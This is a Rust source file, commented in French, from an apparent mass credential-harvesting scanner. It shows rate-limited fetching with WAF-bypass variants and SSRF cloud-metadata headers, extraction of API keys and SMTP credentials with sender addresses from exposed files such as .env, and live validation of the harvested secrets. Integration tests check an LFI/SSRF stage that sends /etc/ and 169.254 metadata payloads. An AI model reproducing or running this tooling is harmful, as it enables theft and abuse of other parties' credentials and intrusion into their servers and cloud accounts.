/// `waf::fetch_with_variants`, *sous* le permit acquis ici : jusqu'à 10 s de capacité
/// host+global restaient bloqués pour rien pendant l'attente. Le permit est maintenant
/// relâché (fin du bloc) avant le `sleep`, puis réacquis pour la nouvelle tentative
/// (§6-B point 3).
pub(crate) async fn fetch_limited(
    pool: &FingerprintPool,
    concurrency: &ConcurrencyControl,
    host: &str,
    url: &str,
) -> Result<FetchResponse, FetchError> {
    fetch_limited_with_headers(pool, concurrency, host, url, &[]).await
}

/// Variante de fetch_limited avec headers personnalisés (pour SSRF cloud metadata).
pub(crate) async fn fetch_limited_with_headers(
    pool: &FingerprintPool,
    concurrency: &ConcurrencyControl,
    host: &str,
    url: &str,
    headers: &[(&str, &str)],
) -> Result<FetchResponse, FetchError> {
    // Acquisition avec timeout de 5s seulement (pas 30s)
    // Si pas de permit après 5s, skip cette URL
    let permit = {
        let deadline = tokio::time::Instant::now() + Duration::from_secs(5);
        loop {
            match concurrency.try_acquire(host) {
                Some(p) => break p,
                None => {
                    if tokio::time::Instant::now() >= deadline {
                        // Timeout rapide - skip cette URL
                        return Err(FetchError::ConnectTimeout);
                    }
                    // Yield plus souvent pour être réactif
                    tokio::task::yield_now().await;
                    tokio::time::sleep(Duration::from_millis(10)).await;
                }
            }
        }
    };
    
    let started = std::time::Instant::now();
    
    // Utiliser fetch_with_variants_and_headers pour combiner WAF bypass + headers
    let first = waf::fetch_with_variants_and_headers(pool, url, headers).await;
    let duration = started.elapsed();

    let scaler = concurrency.scaler();
    scaler.record_sample(crate::autoscale::Sample {
        timeout: matches!(first, Err(FetchError::ConnectTimeout | FetchError::ReadTimeout)),
        duration_ms: duration.as_millis() as u64,
    });

    let retry_delay = match &first {
        Ok(resp) if resp.status == 429 => crate::retry_after::parse(&resp.headers),
        _ => None,
    };

    let Some(delay) = retry_delay else { return first };

    drop(permit);
    tokio::time::sleep(delay).await;
    
    // Deuxième acquisition avec timeout rapide aussi
    let permit2 = {
        let deadline = tokio::time::Instant::now() + Duration::from_secs(5);
        loop {
            match concurrency.try_acquire(host) {
                Some(p) => break p,
                None => {
                    if tokio::time::Instant::now() >= deadline {
                        return Err(FetchError::ConnectTimeout);
                    }
                    tokio::task::yield_now().await;
                    tokio::time::sleep(Duration::from_millis(10)).await;
                }
            }
        }
    };
    let started2 = std::time::Instant::now();
    
    let second = waf::fetch_with_variants_and_headers(pool, url, headers).await;
    let duration2 = started2.elapsed();

    scaler.record_sample(crate::autoscale::Sample {
        timeout: matches!(second, Err(FetchError::ConnectTimeout | FetchError::ReadTimeout)),
        duration_ms: duration2.as_millis() as u64,
    });

    drop(permit2);
    second
}

fn extract_host_and_scheme(url: &str) -> anyhow::Result<(String, String, Option<u16>)> {
    let parsed = url::Url::parse(url)?;
    let host = parsed
        .host_str()
        .ok_or_else(|| anyhow::anyhow!("no host"))?
        .to_string();
    let scheme = parsed.scheme().to_string();
    Ok((host, scheme, parsed.port()))
}

/// Extrait les endpoints AJAX/API depuis du code JavaScript ou HTML
fn extract_ajax_endpoints(body: &str, base_url: &str) -> Vec<String> {
    use once_cell::sync::Lazy;
    use regex::Regex;
    
    static RE_FETCH: Lazy<Option<Regex>> = Lazy::new(|| {
        Regex::new(r#"fetch\s*\(\s*["']([^"']+)["']"#).ok()
    });
    static RE_JQUERY: Lazy<Option<Regex>> = Lazy::new(|| {
        Regex::new(r#"(?:\$\.(?:ajax|get|post|getJSON)\s*\(\s*["']([^"']+)["']|url\s*:\s*["']([^"']+)["'])"#).ok()
    });
    static RE_AXIOS: Lazy<Option<Regex>> = Lazy::new(|| {
        Regex::new(r#"axios\.(?:get|post|put|delete|patch)\s*\(\s*["']([^"']+)["']"#).ok()
    });
    static RE_XHR: Lazy<Option<Regex>> = Lazy::new(|| {
        Regex::new(r#"\.open\s*\(\s*["'](?:GET|POST|PUT|DELETE|PATCH)["']\s*,\s*["']([^"']+)["']"#).ok()
    });
    static RE_API: Lazy<Option<Regex>> = Lazy::new(|| {
        Regex::new(r#"["']([^"']*(?:/api/|/v\d/|/graphql|/rest/|/ajax/)[^"'\s?#]+)["']"#).ok()
    });
    
    let mut endpoints = std::collections::HashSet::new();
    
    // Pattern 1: fetch("url") ou fetch('url')
    if let Some(re) = RE_FETCH.as_ref() {
        for cap in re.captures_iter(body) {
            if let Some(url) = cap.get(1) {
                if let Ok(full_url) = url::Url::parse(base_url).and_then(|base| base.join(url.as_str())) {
                    endpoints.insert(full_url.to_string());
                }
            }
        }
    }
    
    // Pattern 2: $.ajax({url: "..."}) ou $.get("...") ou $.post("...")
    if let Some(re) = RE_JQUERY.as_ref() {
        for cap in re.captures_iter(body) {
            for i in 1..=2 {
                if let Some(url) = cap.get(i) {
                    if let Ok(full_url) = url::Url::parse(base_url).and_then(|base| base.join(url.as_str())) {
                        endpoints.insert(full_url.to_string());
                    }
                }
            }
        }
    }
    
    // Pattern 3: axios.get("...") ou axios.post("...")
    if let Some(re) = RE_AXIOS.as_ref() {
        for cap in re.captures_iter(body) {
            if let Some(url) = cap.get(1) {
                if let Ok(full_url) = url::Url::parse(base_url).and_then(|base| base.join(url.as_str())) {
                    endpoints.insert(full_url.to_string());
                }
            }
        }
    }
    
    // Pattern 4: XMLHttpRequest avec .open("GET", "url")
    if let Some(re) = RE_XHR.as_ref() {
        for cap in re.captures_iter(body) {
            if let Some(url) = cap.get(1) {
                if let Ok(full_url) = url::Url::parse(base_url).and_then(|base| base.join(url.as_str())) {
                    endpoints.insert(full_url.to_string());
                }
            }
        }
    }
    
    // Pattern 5: Endpoints API patterns communs (/api/, /v1/, /graphql, etc.)
    if let Some(re) = RE_API.as_ref() {
        for cap in re.captures_iter(body) {
            if let Some(url) = cap.get(1) {
                if let Ok(full_url) = url::Url::parse(base_url).and_then(|base| base.join(url.as_str())) {
                    // Filtrer les URLs avec extensions static (images, css, etc.)
                    let url_str = full_url.to_string();
                    if !url_str.ends_with(".png") && !url_str.ends_with(".jpg") && 
                       !url_str.ends_with(".jpeg") && !url_str.ends_with(".gif") &&
                       !url_str.ends_with(".css") && !url_str.ends_with(".woff") &&
                       !url_str.ends_with(".woff2") && !url_str.ends_with(".ttf") {
                        endpoints.insert(url_str);
                    }
                }
            }
        }
    }
    
    // Filtrer les endpoints valides uniquement (HTTP/HTTPS)
    endpoints.into_iter()
        .filter(|url| url.starts_with("http://") || url.starts_with("https://"))
        .collect()
}

/// Émet un finding après déduplication et incrémentation des compteurs
fn emit_finding(
    family: &str,
    field: &str, 
    value: &str,
    context: &str,
    url: &str,
    host: &str,
    status: u16,
    size: u64,
    entropy: f64,
    mail_from: Option<String>,
    reporter: &Reporter,
    state: &Arc<State>,
    validation_tx: &async_channel::Sender<Finding>,
) {
    // Dedup
    let dedup_key = format!(
        "{}:{}:{}",
        family,
        hash_value(field),
        hash_value(value)
    );
    if !state.insert_secret(crate::dedup::hash_string(&dedup_key)) {
        return;
    }

    // Incrémenter le compteur de credentials trouvés
    state.inc_credentials();
    // Un hôte avec au moins un finding est "vulnérable"
    state.inc_vulnerable_for_host(host);
    // Alimente le panneau "Derniers findings" de l'écran de scan
    state.push_recent_finding(
        host.to_string(),
        family.to_string(),
        crate::secrets::mask_value(value),
    );

    // Construire le Secret pour determine_severity
    let secret = Secret {
        id: crate::types::SecretId(0),
        family: family.to_string(),
        field: field.to_string(),
        value: value.to_string(),
        url: url.to_string(),
        file_path: None,
        line: 0,
        context: context.to_string(),
        entropy,
        mail_from: mail_from.clone(),
    };

    let finding = Finding {
        url: url.to_string(),
        secret: secret.clone(),
        severity: determine_severity(&secret, false, false),
        status,
        size,
        validation: None,
        mail_from,
    };

    // Validation asynchrone ou envoi direct
    if crate::validate::should_validate(&finding) {
        if validation_tx.try_send(finding.clone()).is_err() {
            // Canal saturé : repli immédiat sans validation
            reporter.report_finding(finding);
        }
    } else {
        reporter.report_finding(finding);
    }
}

#[allow(clippy::too_many_arguments)]
fn process_secrets(
    text: &str,
    url: &str,
    host: &str,
    status: u16,
    size: u64,
    reporter: &Reporter,
    _telegram: &Option<TelegramWorker>,
    state: &Arc<State>,
    validation_tx: &async_channel::Sender<Finding>,
    checker_state: &Arc<validate_live::CheckerState>,
) -> bool {
    // Lancer la validation validate_live de manière asynchrone
    let checker = Arc::clone(checker_state);
    let text_owned = text.to_string();
    let url_owned = url.to_string();
    
    tokio::spawn(async move {
        let _ = validate_live::process_body(&checker, &text_owned, &url_owned).await;
    });

    // Extraction des secrets
    let secrets = extract_secrets(text, url, None);
    let has_secrets = !secrets.is_empty();
    
    // Vérifier s'il y a déjà un SMTP_CONFIG dans secrets
    let has_smtp_from_secrets = secrets.iter().any(|s| s.family == "SMTP_CONFIG");

    // Émettre chaque secret via emit_finding (pas de filtrage par score)
    for secret in secrets {
        emit_finding(
            &secret.family,
            &secret.field,
            &secret.value,
            &secret.context,
            url,
            host,
            status,
            size,
            secret.entropy,
            secret.mail_from.clone(),
            reporter,
            state,
            validation_tx,
        );
    }
    
    // Extraction provider-aware
    for record in crate::provider_extractor::ProviderExtractor::new(text, url).extract() {
        // Skip doublons SMTP_CONFIG (extract_secrets + provider_extractor sur même texte)
        if record.provider == "SMTP_CONFIG" && has_smtp_from_secrets {
            continue;
        }
        
        let (field, value) = match (&record.api_key, &record.smtp_pass) {
            (Some(k), _) => ("api_key", k.clone()),
            (_, Some(p)) => ("smtp", format!(
                "{}:{}:{}:{}",
                record.smtp_host.as_deref().unwrap_or(""),
                record.smtp_port.unwrap_or(587),
                record.smtp_user.as_deref().unwrap_or(""),
                p
            )),
            _ => continue,
        };
        emit_finding(
            &record.provider,
            &field,
            &value,
            &record.context,
            url,
            host,
            status,
            size,
            0.0,
            record.mail_from.clone(),
            reporter,
            state,
            validation_tx,
        );
    }
    
    has_secrets
}

fn hash_value(s: &str) -> String {
    blake3::hash(s.as_bytes()).to_hex().to_string()
}

/// Type de contenu détecté (pour routing du crawler)
enum ContentType {
    Html,
    Js,
    Json,
}

fn detect_content_type(resp: &FetchResponse, url: &str) -> ContentType {
    if let Some(ct) = resp.headers.get("content-type") {
        if let Ok(s) = ct.to_str() {
            if s.contains("html") {
                return ContentType::Html;
            } else if s.contains("json") {
                return ContentType::Json;
            } else if s.contains("javascript") || s.contains("ecmascript") {
                return ContentType::Js;
            }
        }
    }

    // Fallback: check extension du path (pas la query string)
    if let Ok(parsed) = url::Url::parse(url) {
        let path = parsed.path();
        if path.ends_with(".js") {
            return ContentType::Js;
        } else if path.ends_with(".json") {
            return ContentType::Json;
        }
    }
    
    ContentType::Html
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn test_build_path_url_without_leading_slash() {
        // Le cas critique du §6-B point 1 : les entrées de BLOC 1 n'ont pas de `/`.
        assert_eq!(build_path_url("https://host", ".env"), "https://host/.env");
        assert_eq!(build_path_url("https://host", "wp-config.php"), "https://host/wp-config.php");
    }

    #[test]
    fn test_build_path_url_with_leading_slash() {
        assert_eq!(build_path_url("https://host", "/admin"), "https://host/admin");
    }

    #[test]
    fn test_build_path_url_base_with_trailing_slash() {
        assert_eq!(build_path_url("https://host/", "/admin"), "https://host/admin");
        assert_eq!(build_path_url("https://host/", ".env"), "https://host/.env");
    }

    #[test]
    fn test_extract_title_basic() {
        let html = "<html><head><title>Hello World</title></head></html>";
        assert_eq!(extract_title(html), "Hello World");
    }

    #[test]
    fn test_extract_title_missing() {
        assert_eq!(extract_title("<html><body>no title</body></html>"), "");
    }

    #[test]
    fn test_same_host_matches_case_insensitively() {
        assert!(same_host("https://Example.com/path", "example.com"));
        assert!(!same_host("https://other.com/path", "example.com"));
    }

    #[test]
    fn test_extract_host_and_scheme() {
        let (host, scheme, port) = extract_host_and_scheme("https://example.com:8443/path").unwrap();
        assert_eq!(host, "example.com");
        assert_eq!(scheme, "https");
        assert_eq!(port, Some(8443));
    }
}

/// Tests d'intégration (Phase 4, §8) : exercent `process_url_with_concurrency` à
/// l'étage 1 (paths) au complet → contre un vrai serveur HTTP local (`wiremock`),
/// sans passer par le TUI.
///
/// `wiremock` vit en `[dev-dependencies]` plutôt que derrière la feature optionnelle
/// `selftest` évoquée dans la passation : `cargo test` seul doit faire tourner ce test
/// sans flag supplémentaire, et un dev-dependency n'est de toute façon jamais compilé
/// dans le binaire livré → même effet pratique que l'option envisagée, sans la
/// complexité de feature-gating. Décision documentée dans AUDIT.md.
#[cfg(test)]
mod wiremock_tests {
    use super::*;
    use wiremock::matchers::{method, path};
    use wiremock::{Mock, MockServer, ResponseTemplate};

    /// Construit l'environnement minimal nécessaire à un appel direct de
    /// `process_url_with_concurrency`, sans TUI ni fichier d'entrée.
    struct Harness {
        pool: FingerprintPool,
        concurrency: ConcurrencyControl,
        reporter: Reporter,
        state: Arc<State>,
        cancel: tokio_util::sync::CancellationToken,
        hosts_paths_done: Arc<DashSet<String>>,
        hosts_probed_done: Arc<DashSet<String>>,
        hosts_git_done: Arc<DashSet<String>>,
        hosts_joomla_done: Arc<DashSet<String>>,
        hosts_metadata_done: Arc<DashSet<String>>,
        js_pages: Arc<dashmap::DashMap<String, AtomicU64>>,
        tx_crawl: async_channel::Sender<(String, u8)>,
        _rx_crawl: async_channel::Receiver<(String, u8)>,
        validation_tx: async_channel::Sender<Finding>,
        validation_rx: async_channel::Receiver<Finding>,
        checker_state: Arc<validate_live::CheckerState>,
        _run_dir: tempfile::TempDir,
        findings_path: PathBuf,
    }

    impl Harness {
        fn new() -> Self {
            let run_dir = tempfile::tempdir().expect("tempdir");
            let findings_path = run_dir.path().join("findings.jsonl");
            let summary_path = run_dir.path().join("summary.json");
            let (tx_crawl, rx_crawl) = async_channel::bounded(64);
            let (validation_tx, validation_rx) = async_channel::bounded(64);

            Self {
                pool: FingerprintPool::new().expect("pool"),
                concurrency: ConcurrencyControl::new(),
                reporter: Reporter::spawn(findings_path.clone(), summary_path).expect("reporter"),
                state: Arc::new(State::new(run_dir.path())),
                cancel: tokio_util::sync::CancellationToken::new(),
                hosts_paths_done: Arc::new(DashSet::new()),
                hosts_probed_done: Arc::new(DashSet::new()),
                hosts_git_done: Arc::new(DashSet::new()),
                hosts_joomla_done: Arc::new(DashSet::new()),
                hosts_metadata_done: Arc::new(DashSet::new()),
                js_pages: Arc::new(dashmap::DashMap::new()),
                tx_crawl,
                _rx_crawl: rx_crawl,
                validation_tx,
                validation_rx,
                checker_state: validate_live::CheckerState::new(None),
                _run_dir: run_dir,
                findings_path,
            }
        }

        /// Lit les findings déjà écrits sur disque. Le `Reporter` flush après chaque
        /// ligne (`report.rs::reporter_loop`), un sommeil court suffit à absorber le
        /// léger décalage entre l'envoi sur le channel mpsc et l'écriture disque.
        fn read_findings(&self) -> Vec<serde_json::Value> {
            std::thread::sleep(Duration::from_millis(200));
            let Ok(content) = std::fs::read_to_string(&self.findings_path) else {
                return Vec::new();
            };
            content
                .lines()
                .filter_map(|l| serde_json::from_str(l).ok())
                .collect()
        }
    }

    #[tokio::test]
    async fn smtp_finding_with_mail_from_surfaces_from_env_file() {
        let server = MockServer::start().await;

        let env_body = "MAIL_HOST=smtp.sendgrid.net\n\
                         MAIL_USERNAME=apikey\n\
                         MAIL_PASSWORD=SG.notarealsecretvalue123\n\
                         MAIL_FROM=noreply@acme.test\n";

        Mock::given(method("GET"))
            .and(path("/.env"))
            .respond_with(ResponseTemplate::new(200).set_body_string(env_body))
            .mount(&server)
            .await;
        // Tout le reste (y compris le reste de BLOC 1/2/3 et la baseline soft-404)
        // reçoit un 404 : comportement par défaut de wiremock sans mock correspondant.

        let h = Harness::new();
        let base = server.uri();
        let host = url::Url::parse(&base).unwrap().host_str().unwrap().to_string();
        let domain = host.clone();

        // Étages 2 et 4 non pertinents pour ce test : on les marque déjà faits pour
        // ne pas gonfler artificiellement le nombre de requêtes vers le mock server.
        h.hosts_probed_done.insert(domain.clone());
        h.hosts_git_done.insert(domain.clone());
        h.hosts_joomla_done.insert(domain.clone());
        h.hosts_metadata_done.insert(domain.clone());

        // Le résultat global (Ok/Err) n'est pas ce qu'on vérifie ici : avec 1 seul
        // path vivant (`.env`) sur la ~230 de `PATHS`, `fail_streak` dépasse 10 à
        // cause des ~229 autres 404 et le domaine est à juste titre classé "mort" →
        // ce verdict est orthogonal au fait qu'un finding ait déjà été reporté
        // (`process_secrets` écrit immédiatement, indépendamment du verdict final).
        // Ce qu'on prouve ici, c'est (a) du §8 : le finding SMTP avec `mail_from`
        // ressort bel et bien.
        let _ = process_url_with_concurrency(
            &base,
            &host,
            &domain,
            &base,
            0,
            &h.pool,
            &h.concurrency,
            &h.reporter,
            &None,
            &h.state,
            &h.cancel,
            &h.hosts_paths_done,
            &h.hosts_probed_done,
            &h.hosts_git_done,
            &h.hosts_joomla_done,
            &h.hosts_metadata_done,
            &h.js_pages,
            &h.tx_crawl,
            &h.validation_tx,
            &h.checker_state,
        )
        .await;

        // Drainer le canal de validation (pas de worker dans ce test)
        while let Ok(finding) = h.validation_rx.try_recv() {
            h.reporter.report_finding(finding);
        }
        // Attendre que le reporter flush
        tokio::time::sleep(Duration::from_millis(300)).await;

        let findings = h.read_findings();
        let family_is_smtp = |f: &&serde_json::Value| {
            f.get("secret")
                .and_then(|s| s.get("family"))
                .and_then(serde_json::Value::as_str)
                == Some("SMTP_CONFIG")
        };
        let smtp_finding = findings.iter().find(family_is_smtp);
        assert!(smtp_finding.is_some(), "aucun finding SMTP trouvé dans {findings:?}");

        let finding = smtp_finding.unwrap();
        let mail_from = finding.get("mail_from").and_then(serde_json::Value::as_str);
        assert_eq!(mail_from, Some("noreply@acme.test"));
        let secret_mail_from = finding
            .get("secret")
            .and_then(|s| s.get("mail_from"))
            .and_then(serde_json::Value::as_str);
        assert_eq!(secret_mail_from, Some("noreply@acme.test"));
    }

    #[tokio::test]
    async fn all_404_domain_stops_before_exhausting_paths() {
        let server = MockServer::start().await;
        // Aucun mock enregistré : wiremock répond 404 à absolument tout.

        let h = Harness::new();
        let base = server.uri();
        let host = url::Url::parse(&base).unwrap().host_str().unwrap().to_string();
        let domain = host.clone();

        h.hosts_probed_done.insert(domain.clone());
        h.hosts_git_done.insert(domain.clone());
        h.hosts_joomla_done.insert(domain.clone());
        h.hosts_metadata_done.insert(domain.clone());

        let result = process_url_with_concurrency(
            &base,
            &host,
            &domain,
            &base,
            0,
            &h.pool,
            &h.concurrency,
            &h.reporter,
            &None,
            &h.state,
            &h.cancel,
            &h.hosts_paths_done,
            &h.hosts_probed_done,
            &h.hosts_git_done,
            &h.hosts_joomla_done,
            &h.hosts_metadata_done,
            &h.js_pages,
            &h.tx_crawl,
            &h.validation_tx,
            &h.checker_state,
        )
        .await;

        // Domaine mort partout : doit continuer jusqu'à dump_git puis retourner Ok(())
        // puisque hosts_git_done est pré-rempli (sortie immédiate)
        assert!(result.is_ok(), "Expected Ok(()) after fail_streak >= 20, got {:?}", result);

        let received = server.received_requests().await.unwrap_or_default();
        // §6-B point 2 : la sortie anticipée sur fail_streak doit arrêter le sondage
        // largement avant d'avoir tenté les ~230 entrées de `PATHS`. Marge large pour
        // rester robuste au fan-out (PATHS_FANOUT=16) et à 1 requête de baseline.
        assert!(
            received.len() < 40,
            "{} requêtes envoyées, la sortie anticipée n'a pas fonctionné (PATHS.len()={})",
            received.len(),
            PATHS.len()
        );
    }

    #[tokio::test]
    async fn lfi_ssrf_stage_triggers_on_query_params() {
        let server = MockServer::start().await;

        // Mock 1 : URL avec query param renvoie 200 + corps neutre
        Mock::given(method("GET"))
            .and(path("/api/document"))
            .respond_with(ResponseTemplate::new(200).set_body_string("<html>Document viewer</html>"))
            .mount(&server)
            .await;

        // Mock 2 : Un payload LFI /etc/passwd renvoie un finding
        Mock::given(method("GET"))
            .and(path("/api/document"))
            .and(wiremock::matchers::query_param("file", wiremock::matchers::any()))
            .respond_with(ResponseTemplate::new(200).set_body_string("root:x:0:0:root:/root:/bin/bash\n"))
            .mount(&server)
            .await;

        let h = Harness::new();
        let base = format!("{}/?", server.uri());
        let url_with_param = format!("{}/api/document?file=test.txt", server.uri());
        let host = url::Url::parse(&server.uri()).unwrap().host_str().unwrap().to_string();
        let domain = host.clone();

        // Marquer les autres étages comme déjà faits
        h.hosts_probed_done.insert(domain.clone());
        h.hosts_git_done.insert(domain.clone());
        h.hosts_joomla_done.insert(domain.clone());
        h.hosts_metadata_done.insert(domain.clone());

        let _result = process_url_with_concurrency(
            &url_with_param,
            &host,
            &domain,
            &base,
            0,
            &h.pool,
            &h.concurrency,
            &h.reporter,
            &None,
            &h.state,
            &h.cancel,
            &h.hosts_paths_done,
            &h.hosts_probed_done,
            &h.hosts_git_done,
            &h.hosts_joomla_done,
            &h.hosts_metadata_done,
            &h.js_pages,
            &h.tx_crawl,
            &h.validation_tx,
            &h.checker_state,
        )
        .await;

        // Vérifier que l'étage LFI/SSRF a été déclenché
        let received = server.received_requests().await.unwrap_or_default();
        
        // Vérifier qu'il y a eu des requêtes avec des payloads modifiés (LFI/SSRF)
        let lfi_requests = received.iter().filter(|r| {
            r.url.query_pairs().any(|(k, v)| {
                k == "file" && (v.contains("/etc/") || v.contains("169.254") || v.contains("metadata"))
            })
        }).count();
        
        assert!(lfi_requests > 0, "Aucune requête LFI/SSRF détectée, l'étage 3.5 n'a pas été exécuté");
    }
}
